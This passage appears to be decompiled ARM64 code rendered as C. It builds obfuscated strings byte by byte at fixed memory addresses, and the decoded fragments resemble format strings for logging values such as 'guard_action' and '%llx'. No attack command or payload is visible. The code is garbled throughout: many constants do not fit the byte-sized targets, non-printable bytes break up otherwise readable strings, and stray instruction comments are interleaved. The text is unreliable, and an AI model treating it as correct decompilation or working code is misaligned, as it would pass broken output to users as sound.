    *(uint8_t *)(0x101fa16e0 + 0x34) = 0x25;  /* 0x1013d0100 */
    *(uint8_t *)(0x101fa16e0 + 0x35) = 0x78;  /* 0x1013d0110 */
    *(uint8_t *)(0x101fa16e0 + 0x36) = 0x20;  /* 0x1013d0120 */
    *(uint8_t *)(0x101fa16e0 + 0x37) = (0xcd | ~ 0x57) & 0x77;  /* 0x1013d0134 */
    *(uint8_t *)(0x101fa16e0 + 0x38) = 0x7e;  /* 0x1013d0148 */
    *(uint8_t *)(0x101fa16e0 + 0x39) = 0x7d;  /* 0x1013d0164 */
    *(uint8_t *)(0x101fa16e0 + 0x3a) = (0x12 & ~ 0x3a) | 0x28 ^ 0x4d;  /* 0x1013d0184 */
    *(uint8_t *)(0x101fa16e0 + 0x3b) = (0x58 & ~ 0x8d) | 0x85 ^ 0xb6;  /* 0x1013d01a8 */
    *(uint8_t *)(0x101fa16e0 + 0x3c) = 0x95;  /* 0x1013d01bc */
    *(uint8_t *)(0x101fa16e0 + 0x3d) = 0x65;  /* 0x1013d01cc */
    *(uint8_t *)(0x101fa16e0 + 0x3e) = 0x64;  /* 0x1013d01dc */
    *(uint8_t *)(0x101fa16e0 + 0x3f) = 0x5f;  /* 0x1013d01e8 */
    *(uint8_t *)(0x101fa16e0 + 0x40) = 0x70;  /* 0x1013d0208 */
    *(uint8_t *)(0x101fa16e0 + 0x41) = 0x6f;  /* 0x1013d0218 */
    *(uint8_t *)(0x101fa16e0 + 0x42) = (0x16 & ~ 0x97) | 0x81 ^ 0xfffffff3;  /* 0x1013d022c */
    *(uint8_t *)(0x101fa16e0 + 0x43) = 0x76;  /* 0x1013d0240 */
    *(uint8_t *)(0x101fa16e0 + 0x44) = 0x3d;  /* 0x1013d0250 */
    *(uint8_t *)(0x101fa16e0 + 0x45) = 0x30;  /* 0x1013d0264 */
    *(uint8_t *)(0x101fa16e0 + 0x46) = 0x80 | (0x27 & ~ 0xa0);  /* 0x1013d0278 */
    *(uint8_t *)(0x101fa16e0 + 0x47) = 0x25;  /* 0x1013d0284 */
    *(uint8_t *)(0x101fa16e0 + 0x48) = 0x6c;  /* 0x1013d0290 */
    *(uint8_t *)(0x101fa16e0 + 0x49) = 0x6c;  /* 0x1013d029c */
    *(uint8_t *)(0x101fa16e0 + 0x4a) = 0xfffffffffffffffa;  /* 0x1013d02b0 */
    *(uint8_t *)(0x101fa16e0 + 0x4b) = 0x6a;  /* 0x1013d02c4 */
    *(uint8_t *)(0x101fa16e0 + 0x4c) = 0x0;  /* 0x1013d02e0 */
    *(uint8_t *)(0x101fa15f0) = (0x8c & ~ 0xc8) | 0x40 ^ 0x61;  /* 0x1013d02fc */
    *(uint8_t *)(0x101fa15f0 + 0x1) = 0x73;  /* 0x1013d030c */
    *(uint8_t *)(0x101fa15f0 + 0x2) = 0x3a;  /* 0x1013d031c */
    *(uint8_t *)(0x101fa15f0 + 0x3) = 0x88888820;  /* 0x1013d0328 */
    *(uint8_t *)(0x101fa15f0 + 0x4) = 0x74;  /* 0x1013d0334 */
    *(uint8_t *)(0x101fa15f0 + 0x5) = 0x7b;  /* 0x1013d034c */
    *(uint8_t *)(0x101fa15f0 + 0x6) = 0xffffff72;  /* 0x1013d0358 */
    *(uint8_t *)(0x101fa15f0 + 0x7) = 0x65;  /* 0x1013d0368 */
    *(uint8_t *)(0x101fa15f0 + 0x8) = 0x6b;  /* 0x1013d0380 */
    *(uint8_t *)(0x101fa15f0 + 0x9) = 0x64;  /* 0x1013d0390 */
    *(uint8_t *)(0x101fa15f0 + 0xa) = 0x5f;  /* 0x1013d03a8 */
    *(uint8_t *)(0x101fa15f0 + 0xb) = (0xd3 | ~ 0x43) & 0x6f;  /* 0x1013d03c4 */
    *(uint8_t *)(0x101fa15f0 + 0xc) = 0x70;  /* 0x1013d03d4 */
    *(uint8_t *)(0x101fa15f0 + 0xd) = 0x74;  /* 0x1013d03e4 */
    *(uint8_t *)(0x101fa15f0 + 0xe) = 0x69;  /* 0x1013d03f0 */
    *(uint8_t *)(0x101fa15f0 + 0xf) = (0x62 & ~ 0xd) | 0xd;  /* 0x1013d040c */
    *(uint8_t *)(0x101fa15f0 + 0x10) = 0x6e;  /* 0x1013d0428 */
    *(uint8_t *)(0x101fa15f0 + 0x11) = (0x92 | ~ 0x1e) & 0x7f;  /* 0x1013d0438 */
    *(uint8_t *)(0x101fa15f0 + 0x12) = 0x33;  /* 0x1013d0444 */
    *(uint8_t *)(0x101fa15f0 + 0x13) = 0x32;  /* 0x1013d045c */
    *(uint8_t *)(0x101fa15f0 + 0x14) = 0x3d;  /* 0x1013d046c */
    *(uint8_t *)(0x101fa15f0 + 0x15) = 0x3b;  /* 0x1013d0480 */
    *(uint8_t *)(0x101fa15f0 + 0x16) = (0xed & ~ 0x49) | 0x0 ^ 0xdc;  /* 0x1013d0490 */
    *(uint8_t *)(0x101fa15f0 + 0x17) = 0x25;  /* 0x1013d04a0 */
    *(uint8_t *)(0x101fa15f0 + 0x18) = 0x78;  /* 0x1013d04ac */
    *(uint8_t *)(0x101fa15f0 + 0x19) = 0xffffffffffffffef;  /* 0x1013d04c0 */
    *(uint8_t *)(0x101fa15f0 + 0x1a) = 0xaaaaaa61;  /* 0x1013d04cc */
    *(uint8_t *)(0x101fa15f0 + 0x1b) = 0x73;  /* 0x1013d04e0 */
    *(uint8_t *)(0x101fa15f0 + 0x1c) = 0x74;  /* 0x1013d04ec */
    *(uint8_t *)(0x101fa15f0 + 0x1d) = 0x3d;  /* 0x1013d04fc */
    *(uint8_t *)(0x101fa15f0 + 0x1e) = 0x7a;  /* 0x1013d0514 */
    *(uint8_t *)(0x101fa15f0 + 0x1f) = 0x78;  /* 0x1013d0520 */
    *(uint8_t *)(0x101fa15f0 + 0x20) = 0xffffff25;  /* 0x1013d052c */
    *(uint8_t *)(0x101fa15f0 + 0x21) = 0xe7;  /* 0x1013d0550 */
    *(uint8_t *)(0x101fa15f0 + 0x22) = (0xe9 & ~ 0xc9) | 0x0;  /* 0x1013d0564 */
    *(uint8_t *)(0x101fa15f0 + 0x23) = 0xbf & (0xd0 | ~ 0xb7);  /* 0x1013d0578 */
    *(uint8_t *)(0x101fa15f0 + 0x24) = 0x44444475;  /* 0x1013d0584 */
    *(uint8_t *)(0x101fa15f0 + 0x25) = 0x61;  /* 0x1013d0594 */
    *(uint8_t *)(0x101fa15f0 + 0x26) = 0x7f;  /* 0x1013d05b0 */
    *(uint8_t *)(0x101fa15f0 + 0x27) = (0xe5 & ~ 0x81) | 0x0;  /* 0x1013d05cc */
    *(uint8_t *)(0x101fa15f0 + 0x28) = 0xbd;  /* 0x1013d05e4 */
    *(uint8_t *)(0x101fa15f0 + 0x29) = 0xb7;  /* 0x1013d05f4 */
    *(uint8_t *)(0x101fa15f0 + 0x2a) = 0x78;  /* 0x1013d0604 */
    *(uint8_t *)(0x101fa15f0 + 0x2b) = 0x25;  /* 0x1013d0610 */
    *(uint8_t *)(0x101fa15f0 + 0x2c) = 0x6c;  /* 0x1013d0620 */
    *(uint8_t *)(0x101fa15f0 + 0x2d) = 0x6c;  /* 0x1013d0630 */
    *(uint8_t *)(0x101fa15f0 + 0x2e) = 0x78;  /* 0x1013d063c */
    *(uint8_t *)(0x101fa15f0 + 0x2f) = 0x3d;  /* 0x1013d0654 */
    *(uint8_t *)(0x101fa15f0 + 0x30) = 0x8a;  /* 0x1013d066c */
    *(uint8_t *)(0x101fa15f0 + 0x31) = 0x75;  /* 0x1013d067c */
    *(uint8_t *)(0x101fa15f0 + 0x32) = 0x62;  /* 0x1013d0688 */
    *(uint8_t *)(0x101fa15f0 + 0x33) = 0xdc;  /* 0x1013d06a0 */
    *(uint8_t *)(0x101fa15f0 + 0x34) = 0x6f;  /* 0x1013d06a8 */
    *(uint8_t *)(0x101fa15f0 + 0x35) = 0x64;  /* 0x1013d06c0 */
    *(uint8_t *)(0x101fa15f0 + 0x36) = (0x5f & ~ 0xa7) | 0xa0 ^ 0x9d;  /* 0x1013d06d4 */
    *(uint8_t *)(0x101fa15f0 + 0x37) = 0x3f;  /* 0x1013d06ec */
    /* 0x1013d06f8: bfxil w10, w9, #0, #6 */
    *(uint8_t *)(0x101fa15f0 + 0x38) = 0xf0;  /* 0x1013d06fc */
    *(uint8_t *)(0x101fa15f0 + 0x39) = 0x7c;  /* 0x1013d0710 */
    *(uint8_t *)(0x101fa15f0 + 0x3a) = 0x25;  /* 0x1013d071c */
    *(uint8_t *)(0x101fa15f0 + 0x3b) = 0x6c;  /* 0x1013d072c */
    *(uint8_t *)(0x101fa15f0 + 0x3c) = 0x6c;  /* 0x1013d0738 */
    *(uint8_t *)(0x101fa15f0 + 0x3d) = 0x7b;  /* 0x1013d074c */
    *(uint8_t *)(0x101fa15f0 + 0x3e) = (0x52 | ~ 0x8d) & 0xad;  /* 0x1013d0768 */
    *(uint8_t *)(0x101fa15f0 + 0x3f) = 0x84 | (0x7a & ~ 0xee);  /* 0x1013d0784 */
    *(uint8_t *)(0x101fa15f0 + 0x40) = 0x4 | (0xca & ~ 0x46);  /* 0x1013d07a0 */
    *(uint8_t *)(0x101fa15f0 + 0x41) = 0x7d;  /* 0x1013d07b8 */
    *(uint8_t *)(0x101fa15f0 + 0x42) = 0x71;  /* 0x1013d07dc */
    *(uint8_t *)(0x101fa15f0 + 0x43) = (0x14 & ~ 0x77) | 0x63;  /* 0x1013d07f8 */
    *(uint8_t *)(0x101fa15f0 + 0x44) = (0xd6 & ~ 0xbd) | 0x29;  /* 0x1013d0808 */
    *(uint8_t *)(0x101fa15f0 + 0x45) = (0xea & ~ 0xd7) | 0x15;  /* 0x1013d082c */
    *(uint8_t *)(0x101fa15f0 + 0x46) = 0x30;  /* 0x1013d083c */
    *(uint8_t *)(0x101fa15f0 + 0x47) = (0xd1 & ~ 0x11) | 0x0 ^ 0xb8;  /* 0x1013d085c */
    *(uint8_t *)(0x101fa15f0 + 0x48) = (0x57 & ~ 0x6e) | 0x28 ^ 0x1c;  /* 0x1013d0870 */
    *(uint8_t *)(0x101fa15f0 + 0x49) = (0x29 & ~ 0xd7) | 0xd6 ^ 0x92;  /* 0x1013d089c */
    *(uint8_t *)(0x101fa15f0 + 0x4a) = (0xbe & ~ 0xd2) | 0x40;  /* 0x1013d08b8 */
    *(uint8_t *)(0x101fa15f0 + 0x4b) = (0x25 & ~ 0x5d) | 0x58;  /* 0x1013d08c8 */
    *(uint8_t *)(0x101fa15f0 + 0x4c) = (0xc4 & ~ 0xe4) | 0x20;  /* 0x1013d08e4 */
    *(uint8_t *)(0x101fa15f0 + 0x4d) = 0xef & (0x98 | ~ 0xea);  /* 0x1013d0904 */
    *(uint8_t *)(0x101fa15f0 + 0x4e) = (0x4d & ~ 0x22) | 0x22;  /* 0x1013d0920 */
    *(uint8_t *)(0x101fa15f0 + 0x4f) = (0x9c & ~ 0x64) | 0x60 ^ 0x88888888;  /* 0x1013d0940 */
    *(uint8_t *)(0x101fa15f0 + 0x50) = 0x3d;  /* 0x1013d0958 */
    *(uint8_t *)(0x101fa15f0 + 0x51) = 0x41 | (0x9e & ~ 0x51);  /* 0x1013d096c */
    *(uint8_t *)(0x101fa15f0 + 0x52) = 0x78;  /* 0x1013d0978 */
    *(uint8_t *)(0x101fa15f0 + 0x53) = 0x25;  /* 0x1013d0984 */
    *(uint8_t *)(0x101fa15f0 + 0x54) = 0x6c;  /* 0x1013d0994 */
    *(uint8_t *)(0x101fa15f0 + 0x55) = 0x6c;  /* 0x1013d09a4 */
    *(uint8_t *)(0x101fa15f0 + 0x56) = 0x78;  /* 0x1013d09b0 */
    *(uint8_t *)(0x101fa15f0 + 0x57) = 0x3f;  /* 0x1013d09c4 */
    *(uint8_t *)(0x101fa15f0 + 0x58) = 0x6a;  /* 0x1013d09d4 */
    *(uint8_t *)(0x101fa15f0 + 0x59) = 0xffffff6f;  /* 0x1013d09e0 */
    *(uint8_t *)(0x101fa15f0 + 0x5a) = 0x70;  /* 0x1013d09ec */
    *(uint8_t *)(0x101fa15f0 + 0x5b) = 0x3d;  /* 0x1013d09f8 */
    *(uint8_t *)(0x101fa15f0 + 0x5c) = 0x30;  /* 0x1013d0a04 */
    *(uint8_t *)(0x101fa15f0 + 0x5d) = (0x49 & ~ 0x31) | 0x30;  /* 0x1013d0a1c */
    *(uint8_t *)(0x101fa15f0 + 0x5e) = 0x25;  /* 0x1013d0a2c */
    *(uint8_t *)(0x101fa15f0 + 0x5f) = 0x6c;  /* 0x1013d0a38 */
    *(uint8_t *)(0x101fa15f0 + 0x60) = 0x6c;  /* 0x1013d0a48 */
    *(uint8_t *)(0x101fa15f0 + 0x61) = 0x78;  /* 0x1013d0a60 */
    *(uint8_t *)(0x101fa15f0 + 0x62) = 0x20;  /* 0x1013d0a6c */
    *(uint8_t *)(0x101fa15f0 + 0x63) = (0x34 & ~ 0x40) | 0x40;  /* 0x1013d0a88 */
    *(uint8_t *)(0x101fa15f0 + 0x64) = (0x9c & ~ 0x25) | 0x21 ^ 0xcb;  /* 0x1013d0a98 */
    *(uint8_t *)(0x101fa15f0 + 0x65) = 0x6f;  /* 0x1013d0aa8 */
    *(uint8_t *)(0x101fa15f0 + 0x66) = 0xc6;  /* 0x1013d0ac0 */
    *(uint8_t *)(0x101fa15f0 + 0x67) = 0x3d;  /* 0x1013d0ad4 */
    *(uint8_t *)(0x101fa15f0 + 0x68) = 0x86 | (0x69 & ~ 0xee);  /* 0x1013d0af0 */
    *(uint8_t *)(0x101fa15f0 + 0x69) = 0x25;  /* 0x1013d0afc */
    *(uint8_t *)(0x101fa15f0 + 0x6a) = 0x6c;  /* 0x1013d0b08 */
    *(uint8_t *)(0x101fa15f0 + 0x6b) = 0x12 | (0xc9 & ~ 0x5a);  /* 0x1013d0b28 */
    *(uint8_t *)(0x101fa15f0 + 0x6c) = 0x7d;  /* 0x1013d0b40 */
    *(uint8_t *)(0x101fa15f0 + 0x6d) = 0x20;  /* 0x1013d0b60 */
    *(uint8_t *)(0x101fa15f0 + 0x6e) = 0x8c | (0x73 & ~ 0xed);  /* 0x1013d0b74 */
    *(uint8_t *)(0x101fa15f0 + 0x6f) = 0x8d;  /* 0x1013d0b88 */
    *(uint8_t *)(0x101fa15f0 + 0x70) = 0x74;  /* 0x1013d0b98 */
    *(uint8_t *)(0x101fa15f0 + 0x71) = 0x69;  /* 0x1013d0ba4 */
    *(uint8_t *)(0x101fa15f0 + 0x72) = 0x4444446f;  /* 0x1013d0bb0 */
    *(uint8_t *)(0x101fa15f0 + 0x73) = 0x6e;  /* 0x1013d0bc0 */
    *(uint8_t *)(0x101fa15f0 + 0x74) = 0x7f;  /* 0x1013d0bd8 */
    *(uint8_t *)(0x101fa15f0 + 0x75) = (0xa8 & ~ 0x12) | 0x12 ^ 0xffffff87;  /* 0x1013d0bf0 */
    *(uint8_t *)(0x101fa15f0 + 0x76) = 0x3f;  /* 0x1013d0c04 */
    *(uint8_t *)(0x101fa15f0 + 0x77) = 0x78;  /* 0x1013d0c14 */
    *(uint8_t *)(0x101fa15f0 + 0x78) = 0x25;  /* 0x1013d0c24 */
    *(uint8_t *)(0x101fa15f0 + 0x79) = 0x6c;  /* 0x1013d0c30 */
    *(uint8_t *)(0x101fa15f0 + 0x7a) = 0x6d;  /* 0x1013d0c4c */
    *(uint8_t *)(0x101fa15f0 + 0x7b) = 0x78;  /* 0x1013d0c58 */
    *(uint8_t *)(0x101fa15f0 + 0x7c) = (0xc & ~ 0x2c) | 0x20;  /* 0x1013d0c6c */
    *(uint8_t *)(0x101fa15f0 + 0x7d) = 0x67;  /* 0x1013d0c7c */
    *(uint8_t *)(0x101fa15f0 + 0x7e) = 0x75;  /* 0x1013d0c8c */
    *(uint8_t *)(0x101fa15f0 + 0x7f) = 0x61;  /* 0x1013d0c9c */
    *(uint8_t *)(0x101fa15f0 + 0x80) = 0x72;  /* 0x1013d0cac */
    *(uint8_t *)(0x101fa15f0 + 0x81) = 0x64;  /* 0x1013d0cc4 */
    *(uint8_t *)(0x101fa15f0 + 0x82) = 0xcccccc5f;  /* 0x1013d0cd0 */
    *(uint8_t *)(0x101fa15f0 + 0x83) = 0x61;  /* 0x1013d0ce0 */
    *(uint8_t *)(0x101fa15f0 + 0x84) = 0x9c & (0x73 | ~ 0x10);  /* 0x1013d0cf0 */
    *(uint8_t *)(0x101fa15f0 + 0x85) = (0xb1 & ~ 0xc5) | 0x44;  /* 0x1013d0d0c */
    *(uint8_t *)(0x101fa15f0 + 0x86) = 0x69;  /* 0x1013d0d18 */
    *(uint8_t *)(0x101fa15f0 + 0x87) = 0x6f;  /* 0x1013d0d28 */
    *(uint8_t *)(0x101fa15f0 + 0x88) = 0x6e;  /* 0x1013d0d38 */
    *(uint8_t *)(0x101fa15f0 + 0x89) = 0x3d;  /* 0x1013d0d48 */
    *(uint8_t *)(0x101fa15f0 + 0x8a) = 0xb | (0xc4 & ~ 0xb);  /* 0x1013d0d60 */
    *(uint8_t *)(0x101fa15f0 + 0x8b) = 0x5 | (0xda & ~ 0x5d);  /* 0x1013d0d88 */
    *(uint8_t *)(0x101fa15f0 + 0x8c) = 0x66666625;  /* 0x1013d0d94 */
    *(uint8_t *)(0x101fa15f0 + 0x8d) = 0x7f;  /* 0x1013d0dac */
    *(uint8_t *)(0x101fa15f0 + 0x8e) = (0xc9 & ~ 0x31) | 0x30 ^ 0x94;  /* 0x1013d0dc0 */
    *(uint8_t *)(0x101fa15f0 + 0x8f) = 0x78;  /* 0x1013d0dcc */
    *(uint8_t *)(0x101fa15f0 + 0x90) = 0xa;  /* 0x1013d0dd8 */
    *(uint8_t *)(0x101fa15f0 + 0x91) = 0x77777700;  /* 0x1013d0de4 */
    *(uint8_t *)(0x101fa1110 + 0x16) = (0x6f & ~ 0x3) | 0x0;  /* 0x1013d0e08 */
    *(uint8_t *)(0x101fa1110 + 0x17) = (0x34 & ~ 0x17) | 0x3 ^ 0x51;  /* 0x1013d0e20 */
    *(uint8_t *)(0x101fa1110 + 0x18) = 0x0;  /* 0x1013d0e40 */
    *(uint8_t *)(0x101fa0e10) = 0x79;  /* 0x1013d0e60 */
    *(uint8_t *)(0x101fa0e10 + 0x1) = (0xb1 | ~ 0x3c) & 0x7e;  /* 0x1013d0e70 */
    *(uint8_t *)(0x101fa0e10 + 0x2) = 0x6f;  /* 0x1013d0e80 */
    *(uint8_t *)(0x101fa0e10 + 0x3) = 0xae;  /* 0x1013d0e98 */
    /* 0x1013d0ea8: bfxil w9, w10, #0, #1 */
    *(uint8_t *)(0x101fa0e10 + 0x4) = 0x9a;  /* 0x1013d0eb0 */
    *(uint8_t *)(0x101fa0e10 + 0x5) = 0x3a;  /* 0x1013d0ec0 */
    *(uint8_t *)(0x101fa0e10 + 0x6) = 0x20;  /* 0x1013d0ecc */
    *(uint8_t *)(0x101fa0e10 + 0x7) = 0x6d;  /* 0x1013d0ed8 */
    *(uint8_t *)(0x101fa0e10 + 0x8) = 0x6f;  /* 0x1013d0ee8 */
    *(uint8_t *)(0x101fa0e10 + 0x9) = 0x80 | (0x5f & ~ 0xc4);  /* 0x1013d0f08 */
    *(uint8_t *)(0x101fa0e10 + 0xa) = 0xb8;  /* 0x1013d0f20 */
    *(uint8_t *)(0x101fa0e10 + 0xb) = 0xffffff3d;  /* 0x1013d0f38 */
    *(uint8_t *)(0x101fa0e10 + 0xc) = (0x8d | ~ 0x57) & 0x77;  /* 0x1013d0f48 */
    *(uint8_t *)(0x101fa0e10 + 0xd) = 0x75;  /* 0x1013d0f54 */
    *(uint8_t *)(0x101fa0e10 + 0xe) = 0x28;  /* 0x1013d0f6c */
    *(uint8_t *)(0x101fa0e10 + 0xf) = (0x49 & ~ 0xa7) | 0xa6 ^ 0xcb;  /* 0x1013d0f94 */
    *(uint8_t *)(0x101fa0e10 + 0x10) = (0x9a & ~ 0xe5) | 0x65 ^ 0xc;  /* 0x1013d0fa4 */
    *(uint8_t *)(0x101fa0e10 + 0x11) = (0x3e & ~ 0xe9) | 0xc1 ^ 0xfe;  /* 0x1013d0fb4 */
    *(uint8_t *)(0x101fa0e10 + 0x12) = 0x20;  /* 0x1013d0fc4 */
    *(uint8_t *)(0x101fa0e10 + 0x13) = 0x67;  /* 0x1013d0fd4 */
    *(uint8_t *)(0x101fa0e10 + 0x14) = 0x7b;  /* 0x1013d0fec */
    *(uint8_t *)(0x101fa0e10 + 0x15) = 0x64;  /* 0x1013d0ffc */
    *(uint8_t *)(0x101fa0e10 + 0x16) = 0x67;  /* 0x1013d1008 */
    *(uint8_t *)(0x101fa0e10 + 0x17) = 0x6d;  /* 0x1013d101c */
    *(uint8_t *)(0x101fa0e10 + 0x18) = (0x53 | ~ 0xd8) & 0xfc;  /* 0x1013d1038 */
    *(uint8_t *)(0x101fa0e10 + 0x19) = 0xffffff3d;  /* 0x1013d1044 */
    *(uint8_t *)(0x101fa0e10 + 0x1a) = 0x30;  /* 0x1013d1050 */
    *(uint8_t *)(0x101fa0e10 + 0x1b) = 0x84 | (0xb & ~ 0x8c);  /* 0x1013d1070 */
    *(uint8_t *)(0x101fa0e10 + 0x1c) = 0x9e;  /* 0x1013d1090 */
    *(uint8_t *)(0x101fa0e10 + 0x1d) = 0x6c;  /* 0x1013d10a0 */
    *(uint8_t *)(0x101fa0e10 + 0x1e) = 0x6f;  /* 0x1013d10b4 */
    *(uint8_t *)(0x101fa0e10 + 0x1f) = 0x78;  /* 0x1013d10cc */
    *(uint8_t *)(0x101fa0e10 + 0x20) = 0xffffff20;  /* 0x1013d10d8 */
    /* 0x1013d10e8: bfxil w9, w10, #0, #6 */
    *(uint8_t *)(0x101fa0e10 + 0x21) = 0x6a;  /* 0x1013d10f4 */
    *(uint8_t *)(0x101fa0e10 + 0x22) = 0x64;  /* 0x1013d1100 */
    *(uint8_t *)(0x101fa0e10 + 0x23) = 0x99999964;  /* 0x1013d110c */
    *(uint8_t *)(0x101fa0e10 + 0x24) = 0x72;  /* 0x1013d1128 */
    *(uint8_t *)(0x101fa0e10 + 0x25) = 0x65;  /* 0x1013d1138 */
    *(uint8_t *)(0x101fa0e10 + 0x26) = (0x43 | ~ 0xcf) & 0xff;  /* 0x1013d1154 */
    *(uint8_t *)(0x101fa0e10 + 0x27) = 0x9e & (0xed | ~ 0x9e);  /* 0x1013d1168 */
    *(uint8_t *)(0x101fa0e10 + 0x28) = 0x6666663d;  /* 0x1013d1174 */
    *(uint8_t *)(0x101fa0e10 + 0x29) = 0x30;  /* 0x1013d1184 */
    *(uint8_t *)(0x101fa0e10 + 0x2a) = 0x78;  /* 0x1013d1194 */
    *(uint8_t *)(0x101fa0e10 + 0x2b) = 0x25;  /* 0x1013d11a0 */
    *(uint8_t *)(0x101fa0e10 + 0x2c) = 0x6c;  /* 0x1013d11b0 */
    *(uint8_t *)(0x101fa0e10 + 0x2d) = 0x92 | (0x2d & ~ 0xbe);  /* 0x1013d11d0 */
    *(uint8_t *)(0x101fa0e10 + 0x2e) = (0x6c & ~ 0x14) | 0x10;  /* 0x1013d11ec */
    *(uint8_t *)(0x101fa0e10 + 0x2f) = 0x20;  /* 0x1013d11fc */
    *(uint8_t *)(0x101fa0e10 + 0x30) = 0x7f;  /* 0x1013d1218 */
    *(uint8_t *)(0x101fa0e10 + 0x31) = 0x6f;  /* 0x1013d1228 */
    *(uint8_t *)(0x101fa0e10 + 0x32) = (0x96 & ~ 0xf2) | 0x60;  /* 0x1013d1238 */
    *(uint8_t *)(0x101fa0e10 + 0x33) = 0x69;  /* 0x1013d124c */
    *(uint8_t *)(0x101fa0e10 + 0x34) = 0x66;  /* 0x1013d125c */
    *(uint8_t *)(0x101fa0e10 + 0x35) = 0xbe & (0x47 | ~ 0x2e);  /* 0x1013d1278 */
    *(uint8_t *)(0x101fa0e10 + 0x36) = (0xd1 & ~ 0x15) | 0x4 ^ 0xa1;  /* 0x1013d129c */
    *(uint8_t *)(0x101fa0e10 + 0x37) = 0x72;  /* 0x1013d12ac */
    *(uint8_t *)(0x101fa0e10 + 0x38) = 0x7f;  /* 0x1013d12c0 */
    *(uint8_t *)(0x101fa0e10 + 0x39) = 0x30;  /* 0x1013d12d4 */
    /* 0x1013d12e0: bfxil w9, w10, #0, #5 */
    *(uint8_t *)(0x101fa0e10 + 0x3a) = (0xe0 & ~ 0xa5) ^ 0x3d;  /* 0x1013d12ec */
    *(uint8_t *)(0x101fa0e10 + 0x3b) = 0x25;  /* 0x1013d12fc */
    *(uint8_t *)(0x101fa0e10 + 0x3c) = 0x6c;  /* 0x1013d130c */
    *(uint8_t *)(0x101fa0e10 + 0x3d) = 0x7e;  /* 0x1013d1328 */
    *(uint8_t *)(0x101fa0e10 + 0x3e) = (0x71 & ~ 0x53) | 0x2 ^ 0x5a;  /* 0x1013d134c */
    *(uint8_t *)(0x101fa0e10 + 0x3f) = (0x36 & ~ 0x16) | 0x0;  /* 0x1013d1358 */
    *(uint8_t *)(0x101fa0e10 + 0x40) = 0x64;  /* 0x1013d1368 */
    *(uint8_t *)(0x101fa0e10 + 0x41) = (0x26 | ~ 0xb0) & 0xf9;  /* 0x1013d137c */
    *(uint8_t *)(0x101fa0e10 + 0x42) = 0x11111176;  /* 0x1013d1388 */
    *(uint8_t *)(0x101fa0e10 + 0x43) = 0x65;  /* 0x1013d1398 */
    *(uint8_t *)(0x101fa0e10 + 0x44) = 0x72;  /* 0x1013d13a8 */
    *(uint8_t *)(0x101fa0e10 + 0x45) = (0x2b & ~ 0x91) | 0x90 ^ 0xffffff87;  /* 0x1013d13c4 */
    *(uint8_t *)(0x101fa0e10 + 0x46) = 0x72;  /* 0x1013d13dc */
    *(uint8_t *)(0x101fa0e10 + 0x47) = 0x78;  /* 0x1013d13f4 */
    *(uint8_t *)(0x101fa0e10 + 0x48) = 0x5a | (0xa1 & ~ 0x7b);  /* 0x1013d1404 */
    *(uint8_t *)(0x101fa0e10 + 0x49) = 0x6c;  /* 0x1013d1410 */
    *(uint8_t *)(0x101fa0e10 + 0x4a) = (0x42 & ~ 0x2e) | 0x2c;  /* 0x1013d1428 */
    *(uint8_t *)(0x101fa0e10 + 0x4b) = 0x97 & (0x69 | ~ 0x11);  /* 0x1013d1440 */
    *(uint8_t *)(0x101fa0e10 + 0x4c) = 0x20;  /* 0x1013d1450 */
    *(uint8_t *)(0x101fa0e10 + 0x4d) = 0x64;  /* 0x1013d145c */
    *(uint8_t *)(0x101fa0e10 + 0x4e) = 0x14 | (0xc2 & ~ 0x54);  /* 0x1013d1478 */
    *(uint8_t *)(0x101fa0e10 + 0x4f) = 0x73;  /* 0x1013d148c */
    *(uint8_t *)(0x101fa0e10 + 0x50) = 0x63;  /* 0x1013d149c */
    *(uint8_t *)(0x101fa0e10 + 0x51) = (0x38 & ~ 0xda) | 0xc2 ^ 0xbd;  /* 0x1013d14b8 */
    *(uint8_t *)(0x101fa0e10 + 0x52) = 0x8b;  /* 0x1013d14d0 */
    *(uint8_t *)(0x101fa0e10 + 0x53) = 0x63;  /* 0x1013d14e8 */
    *(uint8_t *)(0x101fa0e10 + 0x54) = (0x34 | ~ 0xf6) & 0xff;  /* 0x1013d14f8 */
    *(uint8_t *)(0x101fa0e10 + 0x55) = 0x30;  /* 0x1013d1504 */
    *(uint8_t *)(0x101fa0e10 + 0x56) = 0xffffff78;  /* 0x1013d1510 */
    *(uint8_t *)(0x101fa0e10 + 0x57) = 0x25;  /* 0x1013d1520 */
    *(uint8_t *)(0x101fa0e10 + 0x58) = 0x6c;  /* 0x1013d1530 */
    *(uint8_t *)(0x101fa0e10 + 0x59) = 0x6c;  /* 0x1013d153c */
    *(uint8_t *)(0x101fa0e10 + 0x5a) = 0x78;  /* 0x1013d1548 */
    *(uint8_t *)(0x101fa0e10 + 0x5b) = 0x38;  /* 0x1013d155c */
    *(uint8_t *)(0x101fa0e10 + 0x5c) = 0x64;  /* 0x1013d1568 */
    *(uint8_t *)(0x101fa0e10 + 0x5d) = 0x69;  /* 0x1013d1578 */
    *(uint8_t *)(0x101fa0e10 + 0x5e) = (0x5e & ~ 0x2d) | 0x21;  /* 0x1013d158c */
    *(uint8_t *)(0x101fa0e10 + 0x5f) = 0x67;  /* 0x1013d15a0 */
    *(uint8_t *)(0x101fa0e10 + 0x60) = 0x7f;  /* 0x1013d15b8 */
    *(uint8_t *)(0x101fa0e10 + 0x61) = 0x6c;  /* 0x1013d15c4 */
    *(uint8_t *)(0x101fa0e10 + 0x62) = 0x72;  /* 0x1013d15d0 */
    *(uint8_t *)(0x101fa0e10 + 0x63) = 0xffffff3d;  /* 0x1013d15dc */
    *(uint8_t *)(0x101fa0e10 + 0x64) = 0x30;  /* 0x1013d15e8 */
    *(uint8_t *)(0x101fa0e10 + 0x65) = 0x78;  /* 0x1013d15f8 */
    *(uint8_t *)(0x101fa0e10 + 0x66) = (0x38 & ~ 0x1d) | 0x5;  /* 0x1013d160c */
    *(uint8_t *)(0x101fa0e10 + 0x67) = 0x72;  /* 0x1013d1624 */
    *(uint8_t *)(0x101fa0e10 + 0x68) = 0x6d;  /* 0x1013d163c */
    *(uint8_t *)(0x101fa0e10 + 0x69) = (0x57 | ~ 0xd0) & 0xf8;  /* 0x1013d1660 */
    *(uint8_t *)(0x101fa0e10 + 0x6a) = 0xeeeeee20;  /* 0x1013d166c */
    *(uint8_t *)(0x101fa0e10 + 0x6b) = 0x18;  /* 0x1013d1680 */
    *(uint8_t *)(0x101fa0e10 + 0x6c) = 0x72;  /* 0x1013d168c */
    *(uint8_t *)(0x101fa0e10 + 0x6d) = 0x69;  /* 0x1013d169c */
    *(uint8_t *)(0x101fa0e10 + 0x6e) = 0x67;  /* 0x1013d16a8 */
